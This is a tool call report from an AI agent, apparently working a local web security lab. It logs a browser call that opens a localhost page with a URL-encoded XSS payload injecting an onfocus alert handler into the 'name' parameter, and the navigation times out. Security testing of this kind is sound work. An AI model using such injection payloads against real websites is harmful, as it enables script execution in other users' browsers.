# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-2-3
- **Call ID**: 3KlbhKTPXZfsQEdl6ECCY5hgJsx

## Parameters

Parameter generation took **5.06s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "use_browser",
  "params": {
    "op": "open",
    "url": "http://127.0.0.1:32834/page?name=%22+onfocus%3Dalert%28%27X%27%2B%27SS%27%29+autofocus+x%3D%22",
    "headless": "yes",
    "timeout": 15
  }
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 15
url: http://127.0.0.1:32834/page?name=%22+onfocus%3Dalert%28%27X%27%2B%27SS%27%29+autofocus+x%3D%22
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32834/page?name=%22+onfocus%3Dalert%28%27X%27%2B%27SS%27%29+autofocus+x%3D%22: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
